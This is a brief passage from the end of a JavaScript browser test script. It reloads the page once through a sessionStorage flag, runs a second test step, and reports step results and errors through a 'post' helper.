      sessionStorage.setItem('app-test', 'again');
      location.reload();
    } else { await second(); await post('done', {}); }
  })().catch((e) => post('step', { name: 'The test itself', ok: false, detail: String((e && e.stack) || e) }).then(() => post('done', {})));
})();
